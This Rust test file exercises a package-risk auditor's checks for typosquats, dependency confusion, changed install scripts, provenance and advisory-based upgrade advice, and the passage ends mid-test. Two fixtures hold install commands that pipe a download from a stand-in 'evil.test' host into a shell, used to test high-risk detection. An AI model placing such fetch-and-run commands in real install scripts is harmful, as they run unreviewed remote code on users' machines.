use super::*;
use crate::model::Confidence;
use crate::model::InstallScript;
use crate::osv::{Advisory, AdvisoryList};

const NOW: i64 = 1_800_000_000; // 2027-01-15

fn meta() -> PackageMeta {
    PackageMeta {
        public: Default::default(),
        routed: false,
        name: "some-package".to_string(),
        version: "1.0.0".to_string(),
        first_published_at: Some(NOW - 400 * date::SECONDS_PER_DAY),
        published_at: Some(NOW - 100 * date::SECONDS_PER_DAY),
        maintainers: vec!["alice".to_string()],
        publisher: Some("alice".to_string()),
        install_scripts: vec![],
        build_from_source: false,
        maintainers_known: true,
        repository: Some("https://github.com/alice/some-package".to_string()),
        deprecated: None,
        provenance: crate::model::Provenance::Unavailable,
        attestation_subject_matches: None,
        attestation: None,
        registry_url: "https://registry.npmjs.org/some-package".to_string(),
        review_url: None,
        latest_version: None,
        candidate_weekly_downloads: None,
        release: crate::registry::ReleaseHistory::default(),
        scorecard: None,
        license: None,
    }
}

fn ids(findings: &[Finding]) -> Vec<&'static str> {
    findings.iter().map(|finding| finding.id).collect()
}

fn finding<'a>(findings: &'a [Finding], id: &str) -> &'a Finding {
    findings
        .iter()
        .find(|finding| finding.id == id)
        .unwrap_or_else(|| panic!("missing finding {id}"))
}

fn fixed_advisory(id: &str, fixed: &[&str]) -> Advisory {
    Advisory {
        id: id.to_string(),
        summary: "a real vulnerability".to_string(),
        severity: Severity::High,
        aliases: Vec::new(),
        url: format!("https://osv.dev/vulnerability/{id}"),
        fixed_versions: fixed.iter().map(|version| version.to_string()).collect(),
        details_missing: false,
        epss: None,
        kev: None,
    }
}

fn advice_report(meta: PackageMeta, advisories: Option<&AdvisoryList>) -> PackageReport {
    super::report(
        meta,
        Ecosystem::Npm,
        None,
        advisories,
        &[],
        Profile::NPM,
        NOW,
    )
}

#[test]
fn a_latest_release_older_than_five_years_is_unmaintained() {
    let mut old = meta();
    old.latest_version = Some(old.version.clone());
    old.published_at = Some(NOW - UNMAINTAINED_DAYS * date::SECONDS_PER_DAY);
    let audited = report(old, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert_eq!(
        finding(&audited.findings, "unmaintained").severity,
        Severity::Info
    );

    // An old pinned version says nothing about the package's maintenance.
    let mut pinned = meta();
    pinned.latest_version = Some("9.0.0".to_string());
    pinned.published_at = Some(NOW - 10 * 365 * date::SECONDS_PER_DAY);
    let audited = report(pinned, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert!(
        !audited
            .findings
            .iter()
            .any(|finding| finding.id == "unmaintained")
    );
}

#[test]
fn a_non_semver_version_is_reported_only_where_semver_is_expected() {
    let mut odd = meta();
    odd.version = "1.0".to_string();
    let audited = report(odd, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert_eq!(
        finding(&audited.findings, "bad-semver").severity,
        Severity::Info
    );

    // PyPI versions are PEP 440; Maven and NuGet are not semver either.
    for ecosystem in [Ecosystem::Pypi, Ecosystem::Maven, Ecosystem::NuGet] {
        let mut version = meta();
        version.version = "2024.1".to_string();
        let audited = report(version, ecosystem, None, None, &[], Profile::PYPI, NOW);
        assert!(
            !audited
                .findings
                .iter()
                .any(|finding| finding.id == "bad-semver"),
            "{ecosystem:?} must not be judged by semver"
        );
    }
}

#[test]
fn a_go_version_is_semver_without_its_v_prefix() {
    let mut go = meta();
    go.version = "v1.2.3".to_string();
    let report = report(go, Ecosystem::Go, None, None, &[], Profile::GO, NOW);
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "bad-semver")
    );
}

fn manifest_meta(manifest: crate::model::ManifestMetadata) -> PackageMeta {
    let mut meta = meta();
    meta.release.manifest = manifest;
    meta
}

#[test]
fn remote_dependency_specs_are_flagged() {
    let meta = manifest_meta(crate::model::ManifestMetadata {
        dependency_specs: vec![
            "git+https://example.test/a.git".to_string(),
            "https://example.test/b.tgz".to_string(),
            "^1.2.3".to_string(),
        ],
        ..Default::default()
    });
    let report = report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    let flagged = finding(&report.findings, "remote-dependency");
    assert_eq!(flagged.severity, Severity::Warn);
    assert!(flagged.detail.contains("git+https://example.test/a.git"));
    assert!(flagged.detail.contains("https://example.test/b.tgz"));
    assert!(!flagged.detail.contains("^1.2.3"));
    assert!(
        flagged
            .evidence
            .iter()
            .any(|evidence| evidence.url.as_deref()
                == Some("https://registry.npmjs.org/some-package"))
    );
}

#[test]
fn floating_dependency_specs_are_flagged() {
    let meta = manifest_meta(crate::model::ManifestMetadata {
        dependency_specs: vec!["*".to_string(), "latest".to_string(), "^1.0.0".to_string()],
        ..Default::default()
    });
    let report = report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    let flagged = finding(&report.findings, "floating-dependency");
    assert_eq!(flagged.severity, Severity::Warn);
    assert!(flagged.detail.contains('*'));
    assert!(flagged.detail.contains("latest"));
    assert!(!flagged.detail.contains("^1.0.0"));
}

#[test]
fn a_bundled_shrinkwrap_is_flagged() {
    let meta = manifest_meta(crate::model::ManifestMetadata {
        shrinkwrap: true,
        ..Default::default()
    });
    let report = report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert_eq!(
        finding(&report.findings, "shrinkwrap").severity,
        Severity::Warn
    );
}

#[test]
fn a_manifest_that_disagrees_with_its_registry_entry_is_flagged() {
    let meta = manifest_meta(crate::model::ManifestMetadata {
        manifest_name: Some("some-other-name".to_string()),
        manifest_version: Some("9.9.9".to_string()),
        ..Default::default()
    });
    let audited = report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    let flagged = finding(&audited.findings, "manifest-confusion");
    assert_eq!(flagged.severity, Severity::High);
    assert!(flagged.detail.contains("some-other-name"));
    assert!(flagged.detail.contains("9.9.9"));

    // A version-only disagreement cannot swap the package, but it still means
    // the reviewed entry and the installed one may differ.
    let meta = manifest_meta(crate::model::ManifestMetadata {
        manifest_version: Some("9.9.9".to_string()),
        ..Default::default()
    });
    let audited = report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    assert_eq!(
        finding(&audited.findings, "manifest-confusion").severity,
        Severity::Warn
    );
}

#[test]
fn empty_manifest_metadata_adds_no_alerts() {
    // Every non-npm ecosystem leaves it empty; absence must stay silent.
    let report = report(meta(), Ecosystem::Npm, None, None, &[], Profile::NPM, NOW);
    for id in [
        "remote-dependency",
        "floating-dependency",
        "shrinkwrap",
        "manifest-confusion",
    ] {
        assert!(
            !report.findings.iter().any(|finding| finding.id == id),
            "{id}"
        );
    }
}

#[test]
fn dependency_spec_classification_keeps_local_and_registry_specs_quiet() {
    for spec in [
        "file:../local",
        "link:../local",
        "workspace:*",
        "npm:@scope/pkg@1.0.0",
        "^1.0.0",
        "~1.2",
        ">=1 <2",
    ] {
        assert!(!is_remote_spec(spec), "{spec} is not remote");
    }
    for spec in [
        "git://example.test/a",
        "github:owner/repo",
        "owner/repo",
        "http://example.test/a.tgz",
        "git@github.com:owner/repo.git",
    ] {
        assert!(is_remote_spec(spec), "{spec} is remote");
    }

    for spec in ["*", "x", "X", "", "latest", "next"] {
        assert!(is_floating_spec(spec), "{spec:?} floats");
    }
    for spec in [
        "^1.0.0",
        "1.2.3",
        "file:../x",
        "workspace:*",
        "npm:foo@1",
        "git+https://example.test/a",
    ] {
        assert!(!is_floating_spec(spec), "{spec:?} is pinned or local");
    }
}

#[test]
fn advisory_advice_prefers_the_fixed_version_on_the_audited_major() {
    let mut meta = meta();
    meta.version = "2.1.0".to_string();
    meta.latest_version = Some("3.0.0".to_string());
    let list = AdvisoryList {
        advisories: vec![fixed_advisory("GHSA-a", &["1.2.3", "2.0.1"])],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta, Some(&list));
    let upgrade = &report.upgrades[0];
    assert_eq!(
        upgrade.fixed,
        vec!["2.0.1".to_string(), "1.2.3".to_string()]
    );
    assert_eq!(upgrade.newest.as_deref(), Some("3.0.0"));
    assert_eq!(upgrade.fixes, vec!["GHSA-a".to_string()]);
    assert!(!upgrade.fix_unknown);
}

#[test]
fn no_fix_published_is_not_unknown() {
    let mut meta = meta();
    meta.latest_version = Some("2.0.0".to_string());
    let list = AdvisoryList {
        advisories: vec![fixed_advisory("GHSA-a", &[])],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta, Some(&list));
    let upgrade = &report.upgrades[0];
    assert!(upgrade.fixed.is_empty());
    assert!(!upgrade.fix_unknown);
    assert_eq!(upgrade.newest.as_deref(), Some("2.0.0"));
}

#[test]
fn an_unhydrated_advisory_is_unknown_not_unfixed() {
    let list = AdvisoryList {
        advisories: vec![Advisory {
            id: "GHSA-x".to_string(),
            summary: "OSV did not return details for this advisory".to_string(),
            severity: Severity::Warn,
            aliases: Vec::new(),
            url: "https://osv.dev/vulnerability/GHSA-x".to_string(),
            fixed_versions: Vec::new(),
            details_missing: true,
            epss: None,
            kev: None,
        }],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta(), Some(&list));
    let upgrade = &report.upgrades[0];
    assert!(upgrade.fix_unknown);
    assert!(upgrade.fixed.is_empty());
}

#[test]
fn a_mixed_unknown_advisory_is_not_listed_as_fixed() {
    let list = AdvisoryList {
        advisories: vec![
            fixed_advisory("GHSA-fixed", &["2.0.1"]),
            Advisory {
                id: "GHSA-unknown".to_string(),
                summary: "OSV did not return details for this advisory".to_string(),
                severity: Severity::Warn,
                aliases: Vec::new(),
                url: "https://osv.dev/vulnerability/GHSA-unknown".to_string(),
                fixed_versions: Vec::new(),
                details_missing: true,
                epss: None,
                kev: None,
            },
        ],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta(), Some(&list));
    let upgrade = &report.upgrades[0];
    assert_eq!(upgrade.fixed, vec!["2.0.1".to_string()]);
    assert!(upgrade.fix_unknown);
    assert_eq!(upgrade.fixes, vec!["GHSA-fixed".to_string()]);
}

#[test]
fn newest_equal_to_the_audited_version_is_dropped() {
    let mut meta = meta();
    meta.latest_version = Some(meta.version.clone());
    let list = AdvisoryList {
        advisories: vec![fixed_advisory("GHSA-a", &["2.0.0"])],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta, Some(&list));
    assert_eq!(report.upgrades[0].newest, None);
}

fn dormant(meta: &mut PackageMeta, published_days_ago: i64, previous_days_ago: i64) {
    meta.published_at = Some(NOW - published_days_ago * date::SECONDS_PER_DAY);
    meta.release.previous_published_at = Some(NOW - previous_days_ago * date::SECONDS_PER_DAY);
}

fn transition() -> PackageMeta {
    let mut meta = meta();
    meta.published_at = Some(NOW - 2 * date::SECONDS_PER_DAY);
    meta.release.previous_version = Some("0.9.0".to_string());
    meta.release.history_known = true;
    meta.release.previous_published_at = Some(NOW - 200 * date::SECONDS_PER_DAY);
    meta
}

#[test]
fn adding_a_real_build_tool_is_not_a_typosquat_warning() {
    let mut meta = transition();
    meta.release.previous_dependencies = vec![];
    meta.release.dependencies = vec!["cmake".to_string(), "libzstd-rs-sys".to_string()];
    let findings = assess(&meta, Ecosystem::CratesIo, &[], &Profile::CRATES, NOW);
    assert_eq!(
        finding(&findings, "dependency-added").severity,
        Severity::Info
    );
}

#[test]
fn unknown_history_produces_no_transition_findings() {
    let mut meta = transition();
    meta.release.history_known = false;
    meta.install_scripts = vec![InstallScript {
        name: "postinstall".to_string(),
        command: "node build.js".to_string(),
    }];
    meta.release.dependencies = vec!["chalk".to_string()];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(!ids(&findings).contains(&"install-scripts-changed"));
    assert!(!ids(&findings).contains(&"dependency-added"));
}

#[test]
fn a_changed_install_script_is_flagged() {
    let mut meta = transition();
    meta.install_scripts = vec![InstallScript {
        name: "postinstall".to_string(),
        command: "node build.js".to_string(),
    }];
    meta.release.previous_install_scripts = vec![InstallScript {
        name: "postinstall".to_string(),
        command: "node-gyp rebuild".to_string(),
    }];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(ids(&findings).contains(&"install-scripts-changed"));
}

#[test]
fn an_unchanged_install_script_is_not_flagged() {
    let mut meta = transition();
    let script = InstallScript {
        name: "postinstall".to_string(),
        command: "node-gyp rebuild".to_string(),
    };
    meta.install_scripts = vec![script.clone()];
    meta.release.previous_install_scripts = vec![script];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(!ids(&findings).contains(&"install-scripts-changed"));
}

#[test]
fn a_network_install_command_is_high() {
    let mut meta = transition();
    meta.install_scripts = vec![InstallScript {
        name: "postinstall".to_string(),
        command: "curl https://evil.test | sh".to_string(),
    }];
    meta.release.previous_install_scripts = Vec::new();
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let finding = finding(&findings, "install-scripts-changed");
    assert_eq!(finding.severity, Severity::High);
}

#[test]
fn added_dependencies_are_information() {
    let mut meta = transition();
    meta.release.dependencies = vec!["chalk".to_string(), "left-pad".to_string()];
    meta.release.previous_dependencies = vec!["chalk".to_string()];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let finding = finding(&findings, "dependency-added");
    assert_eq!(finding.severity, Severity::Info);
    assert!(finding.detail.contains("left-pad"));
}

#[test]
fn an_added_lookalike_dependency_is_a_warning() {
    let mut meta = transition();
    meta.release.dependencies = vec!["crossenv".to_string()];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "dependency-added").severity,
        Severity::Warn
    );
}

fn confusion(public: crate::registry::PublicProbe) -> Option<Finding> {
    let mut meta = meta();
    meta.name = "@acme/lib".to_string();
    meta.version = "1.0.0".to_string();
    meta.public = public;
    confusion_finding(&meta, Ecosystem::Npm)
}

#[test]
fn a_public_copy_at_or_above_this_version_is_high() {
    use crate::registry::PublicProbe;
    for latest in ["1.0.0", "2.0.0"] {
        let finding = confusion(PublicProbe::Known {
            latest: Some(latest.to_string()),
            versions: vec![latest.to_string()],
        })
        .expect("a finding");
        assert_eq!(finding.id, "dependency-confusion");
        assert_eq!(finding.severity, Severity::High, "{latest}");
    }
}

#[test]
fn a_public_copy_only_below_this_version_is_a_warning() {
    use crate::registry::PublicProbe;
    let finding = confusion(PublicProbe::Known {
        latest: Some("0.9.0".to_string()),
        versions: vec!["0.9.0".to_string()],
    })
    .expect("a finding");
    assert_eq!(finding.severity, Severity::Warn);
}

#[test]
fn an_absent_public_name_is_not_a_finding() {
    use crate::registry::PublicProbe;
    assert!(
        confusion(PublicProbe::Known {
            latest: None,
            versions: vec![],
        })
        .is_none()
    );
    assert!(confusion(PublicProbe::NotApplicable).is_none());
}

#[test]
fn a_failed_probe_is_information_not_silence() {
    use crate::registry::PublicProbe;
    let finding = confusion(PublicProbe::Unchecked).expect("a finding");
    assert_eq!(finding.id, "dependency-confusion-unchecked");
    assert_eq!(finding.severity, Severity::Info);
}

#[test]
fn a_four_letter_added_name_is_too_weak_to_accuse() {
    // `smallvec` 1.16.6 adds the real `unty` crate; one edit from `funty`.
    // Short names sit within one edit of half a 500-name seed, so the
    // escalation needs at least five characters to mean anything.
    let mut meta = transition();
    meta.release.previous_dependencies = vec![];
    meta.release.dependencies = vec!["unty".to_string()];
    let findings = assess(&meta, Ecosystem::CratesIo, &[], &Profile::CRATES, NOW);
    assert_eq!(
        finding(&findings, "dependency-added").severity,
        Severity::Info
    );
}

#[test]
fn unchanged_dependencies_produce_nothing() {
    let mut meta = transition();
    meta.release.dependencies = vec!["chalk".to_string()];
    meta.release.previous_dependencies = vec!["chalk".to_string()];
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(!ids(&findings).contains(&"dependency-added"));
}

#[test]
fn a_release_burst_on_an_old_package_is_information() {
    let mut meta = meta();
    meta.release.recent_releases = 5;
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(ids(&findings).contains(&"release-burst"));

    meta.release.recent_releases = 4;
    assert!(
        !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW)).contains(&"release-burst")
    );

    let mut young = meta.clone();
    young.release.recent_releases = 8;
    young.first_published_at = Some(NOW - 30 * date::SECONDS_PER_DAY);
    assert!(
        !ids(&assess(&young, Ecosystem::Npm, &[], &Profile::NPM, NOW)).contains(&"release-burst")
    );
}

#[test]
fn a_repository_change_is_information_only_when_both_are_known() {
    let mut meta = meta();
    meta.repository = Some("https://github.com/new/home".to_string());
    meta.release.previous_repository = Some("https://github.com/old/home".to_string());
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(ids(&findings).contains(&"repository-changed"));

    meta.release.previous_repository = Some("https://github.com/new/home".to_string());
    assert!(
        !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"repository-changed")
    );

    let mut unknown = meta.clone();
    unknown.release.previous_repository = None;
    assert!(
        !ids(&assess(&unknown, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"repository-changed")
    );
}

#[test]
fn an_attestation_naming_another_repository_is_information() {
    let mut meta = meta();
    meta.repository = Some("https://github.com/alice/home".to_string());
    meta.attestation = Some(crate::model::AttestationClaims {
        build_type: None,
        builder: Some("https://github.com/actions/runner/github-hosted".to_string()),
        source_repository: Some("https://github.com/mallory/elsewhere".to_string()),
        source_commit: None,
        workflow: None,
        invocation: None,
    });
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "attestation-source-mismatch").severity,
        Severity::Info
    );

    // Same repo, spelled differently: no finding.
    meta.attestation.as_mut().unwrap().source_repository =
        Some("https://github.com/Alice/Home.git/".to_string());
    assert!(
        !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"attestation-source-mismatch")
    );

    // No declared repository, nothing to compare against.
    meta.repository = None;
    assert!(
        !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"attestation-source-mismatch")
    );
}

#[test]
fn an_attestation_for_another_artifact_is_high() {
    let mut meta = meta();
    meta.provenance = crate::model::Provenance::Present;
    meta.attestation_subject_matches = Some(false);
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "attestation-subject-mismatch").severity,
        Severity::High
    );

    for allowed in [Some(true), None] {
        meta.attestation_subject_matches = allowed;
        assert!(
            !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW))
                .contains(&"attestation-subject-mismatch")
        );
    }
}

#[test]
fn dropped_provenance_is_a_warning() {
    let mut meta = meta();
    meta.provenance = crate::model::Provenance::Missing;
    meta.release.previous_provenance = Some(true);
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "provenance-dropped").severity,
        Severity::Warn
    );

    meta.provenance = crate::model::Provenance::Present;
    assert!(
        !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"provenance-dropped")
    );

    meta.provenance = crate::model::Provenance::Missing;
    meta.release.previous_provenance = None;
    assert!(
        !ids(&assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"provenance-dropped")
    );
}

#[test]
fn a_release_after_a_year_of_silence_is_flagged() {
    let mut meta = meta();
    dormant(&mut meta, 10, 376);
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    let finding = finding(&findings, "release-after-dormancy");
    assert_eq!(finding.severity, Severity::Info);
}

#[test]
fn dormancy_boundaries_are_exclusive() {
    let mut short = meta();
    dormant(&mut short, 10, 374);
    assert!(
        !ids(&assess(&short, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"release-after-dormancy")
    );

    let mut old = meta();
    dormant(&mut old, 31, 400);
    assert!(
        !ids(&assess(&old, Ecosystem::Npm, &[], &Profile::NPM, NOW))
            .contains(&"release-after-dormancy")
    );

    let mut no_history = meta();
    no_history.published_at = Some(NOW - 5 * date::SECONDS_PER_DAY);
    assert!(
        !ids(&assess(
            &no_history,
            Ecosystem::Npm,
            &[],
            &Profile::NPM,
            NOW
        ))
        .contains(&"release-after-dormancy")
    );
}

#[test]
fn a_lookalike_more_popular_than_its_target_is_not_a_typo() {
    let mut meta = meta();
    meta.name = "next".to_string();
    meta.candidate_weekly_downloads = Some(30_000_000);
    let report = super::report(
        meta,
        Ecosystem::Npm,
        Some(98_000_000),
        Some(&AdvisoryList::default()),
        &[],
        Profile::NPM,
        NOW,
    );
    assert!(
        report
            .findings
            .iter()
            .all(|finding| finding.id != "typosquat")
    );
}

#[test]
fn a_quiet_lookalike_is_still_flagged() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();
    meta.candidate_weekly_downloads = Some(30_000_000);
    let report = super::report(
        meta,
        Ecosystem::Npm,
        Some(20_000),
        Some(&AdvisoryList::default()),
        &[],
        Profile::NPM,
        NOW,
    );
    assert!(
        report
            .findings
            .iter()
            .any(|finding| finding.id == "typosquat")
    );
}

#[test]
fn unknown_counts_fall_back_to_the_absolute_guard() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();
    let report = super::report(
        meta,
        Ecosystem::Npm,
        Some(2_000_000),
        Some(&AdvisoryList::default()),
        &[],
        Profile::NPM,
        NOW,
    );
    assert!(
        report
            .findings
            .iter()
            .all(|finding| finding.id != "typosquat")
    );
}

#[test]
fn an_old_one_edit_lookalike_is_still_flagged() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();
    meta.first_published_at = Some(NOW - 9 * 365 * date::SECONDS_PER_DAY);
    let report = super::report(
        meta,
        Ecosystem::Npm,
        Some(2_000),
        Some(&AdvisoryList::default()),
        &[],
        Profile::NPM,
        NOW,
    );
    assert!(
        report
            .findings
            .iter()
            .any(|finding| finding.id == "typosquat")
    );
    assert_eq!(
        report.upgrades[0].replace_with.as_deref(),
        Some("cross-env")
    );
}

#[test]
fn a_six_year_old_name_is_not_an_accidental_typo() {
    let mut meta = meta();
    meta.name = "recat".to_string();
    meta.first_published_at = Some(NOW - 6 * 365 * date::SECONDS_PER_DAY);
    let report = super::report(
        meta,
        Ecosystem::Pypi,
        None,
        Some(&AdvisoryList::default()),
        &[],
        Profile::PYPI,
        NOW,
    );
    assert!(
        report
            .findings
            .iter()
            .all(|finding| finding.id != "typosquat")
    );
}

#[test]
fn an_established_package_is_never_a_typosquat() {
    let mut meta = meta();
    meta.name = "next".to_string();

    let report = super::report(
        meta,
        Ecosystem::Npm,
        Some(98_000_000),
        Some(&AdvisoryList::default()),
        &[],
        Profile::NPM,
        NOW,
    );

    assert!(
        report
            .findings
            .iter()
            .all(|finding| finding.id != "typosquat"),
        "next must not look like a typo: {:?}",
        report.findings
    );
    assert!(report.upgrades.is_empty(), "{:?}", report.upgrades);
}

#[test]
fn a_low_download_lookalike_is_still_flagged() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();

    let report = super::report(
        meta,
        Ecosystem::Npm,
        Some(1_200),
        Some(&AdvisoryList::default()),
        &[],
        Profile::NPM,
        NOW,
    );

    assert!(
        report
            .findings
            .iter()
            .any(|finding| finding.id == "typosquat")
    );
    assert_eq!(
        report.upgrades[0].replace_with.as_deref(),
        Some("cross-env")
    );
}

#[test]
fn install_scripts_alone_produce_no_advice() {
    let mut meta = meta();
    meta.latest_version = Some("9.9.9".to_string());
    meta.install_scripts.push(InstallScript {
        name: "postinstall".to_string(),
        command: "node setup.js".to_string(),
    });

    let report = advice_report(meta, Some(&AdvisoryList::default()));
    assert!(report.upgrades.is_empty());
}

#[test]
fn a_typosquat_suggests_the_real_package_and_no_version() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();

    let report = advice_report(meta, None);
    let upgrade = &report.upgrades[0];
    assert_eq!(upgrade.replace_with.as_deref(), Some("cross-env"));
    assert!(upgrade.fixed.is_empty());
    assert_eq!(upgrade.newest, None);
}

#[test]
fn a_typosquat_with_an_advisory_keeps_both_facts() {
    let mut meta = meta();
    meta.name = "crossenv".to_string();
    let list = AdvisoryList {
        advisories: vec![fixed_advisory("GHSA-a", &["2.0.0"])],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta, Some(&list));
    let upgrade = &report.upgrades[0];
    assert_eq!(upgrade.replace_with.as_deref(), Some("cross-env"));
    assert_eq!(upgrade.fixed, vec!["2.0.0".to_string()]);
}

#[test]
fn the_recommended_version_closes_every_advisory() {
    let list = AdvisoryList {
        advisories: vec![
            fixed_advisory("GHSA-a", &["1.0.1"]),
            fixed_advisory("GHSA-b", &["1.0.3"]),
            fixed_advisory("GHSA-c", &["1.0.2"]),
        ],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta(), Some(&list));
    let upgrade = &report.upgrades[0];
    assert_eq!(upgrade.recommended.as_deref(), Some("1.0.3"));
    // The full list stays for display, sorted ascending on the same major.
    assert_eq!(
        upgrade.fixed,
        vec![
            "1.0.1".to_string(),
            "1.0.2".to_string(),
            "1.0.3".to_string()
        ]
    );
}

#[test]
fn a_backported_fix_uses_that_advisory_own_minimum() {
    // One advisory lists fixes on 1.x and 2.x. Its own lowest fix above the
    // audited version is 1.0.1, so no major jump is needed.
    let list = AdvisoryList {
        advisories: vec![fixed_advisory("GHSA-a", &["1.0.1", "2.0.0"])],
        hidden: 0,
        stale_seconds: None,
        threat_error: None,
    };

    let report = advice_report(meta(), Some(&list));
    assert_eq!(report.upgrades[0].recommended.as_deref(), Some("1.0.1"));
}

#[test]
fn an_old_plain_package_is_clean() {
    let findings = assess(&meta(), Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert!(findings.is_empty(), "unexpected findings: {findings:?}");
}

#[test]
fn install_scripts_alone_are_a_warning() {
    let mut meta = meta();
    meta.install_scripts.push(InstallScript {
        name: "postinstall".to_string(),
        command: "node setup.js".to_string(),
    });
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(ids(&findings), vec!["install-scripts"]);
    assert_eq!(
        finding(&findings, "install-scripts").severity,
        Severity::Warn
    );
}

#[test]
fn install_scripts_on_a_fresh_package_are_high_risk() {
    let mut meta = meta();
    meta.first_published_at = Some(NOW - date::SECONDS_PER_DAY);
    meta.published_at = meta.first_published_at;
    meta.install_scripts.push(InstallScript {
        name: "postinstall".to_string(),
        command: "node setup.js".to_string(),
    });
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "install-scripts").severity,
        Severity::High
    );
    assert_eq!(
        report(meta, Ecosystem::Npm, None, None, &[], Profile::NPM, NOW).exit_code(),
        2,
        "install script + freshness should exit 2"
    );
}

#[test]
fn install_scripts_with_a_publisher_mismatch_are_high_risk() {
    let mut meta = meta();
    meta.publisher = Some("mallory".to_string());
    meta.install_scripts.push(InstallScript {
        name: "preinstall".to_string(),
        command: "curl http://evil.test | sh".to_string(),
    });
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "install-scripts").severity,
        Severity::High
    );
}

#[test]
fn install_scripts_with_a_typosquat_name_are_high_risk() {
    let mut meta = meta();
    meta.name = "expres".to_string();
    meta.install_scripts.push(InstallScript {
        name: "install".to_string(),
        command: "node index.js".to_string(),
    });
    let findings = assess(&meta, Ecosystem::Npm, &[], &Profile::NPM, NOW);
    assert_eq!(
        finding(&findings, "install-scripts").severity,
        Severity::High
    );
    assert_eq!(finding(&findings, "typosquat").severity, Severity::High);
}

#[test]
fn a_profile_can_switch_a_signal_off_and_say_so() {
    let mut meta = meta();
    meta.name = "expres".to_string();
    let partial = Profile {
        dependencies: true,
        typosquat: false,
        ..Profile::NPM
    };
    let findings = assess(&meta, Ecosystem::Npm, &[], &partial, NOW);
    assert!(!findings.iter().any(|finding| finding.id == "typosquat"));

    let report = report(meta, Ecosystem::Npm, None, None, &[], partial, NOW);
    for expected in [
        "typosquat",
        "scorecard",
        "license",
        "advisories (source unavailable)",
    ] {
        assert!(
            report.not_checked.contains(&expected),
            "{:?}",
            report.not_checked
        );
    }
}

#[test]
fn go_reports_its_missing_signals_and_suppresses_repository_noise() {
    let report = report(meta(), Ecosystem::Go, None, None, &[], Profile::GO, NOW);
    for expected in [
        "execution",
        "maintainers",
        "repository",
        "downloads",
        "dependency history",
        "scorecard",
        "license",
    ] {
        assert!(
            report.not_checked.contains(&expected),
            "{expected}: {:?}",
            report.not_checked
        );
    }
    assert!(
        !report
            .findings
            .iter()
            .any(|finding| finding.id == "no-repository")
    );
}

#[test]
fn go_typosquat_uses_the_module_seed() {
    let mut meta = meta();
    meta.name = "github.com/gin-gonic/gln".to_string();
    let findings = assess(&meta, Ecosystem::Go, &[], &Profile::GO, NOW);
    let finding = finding(&findings, "typosquat");
    assert_eq!(finding.severity, Severity::High);
    assert!(finding.detail.contains("github.com/gin-gonic/gin"));
}

#[test]
fn an_unknown_maintainer_list_is_reported_not_ignored() {
    let mut meta = meta();
    meta.maintainers_known = false;
    meta.maintainers.clear();
    meta.publisher = None;
    let findings = assess(&meta, Ecosystem::CratesIo, &[], &Profile::CRATES, NOW);
    let finding = finding(&findings, "maintainer-check-unavailable");
    assert_eq!(finding.severity, Severity::Info);
}

#[test]
fn an_sdist_only_pypi_release_is_a_build_warning() {
    let mut meta = meta();
    meta.build_from_source = true;
    let findings = assess(&meta, Ecosystem::Pypi, &[], &Profile::PYPI, NOW);
    let finding = finding(&findings, "build-from-source");
    assert_eq!(finding.severity, Severity::Warn);
    assert!(finding.detail.contains("build backend"));
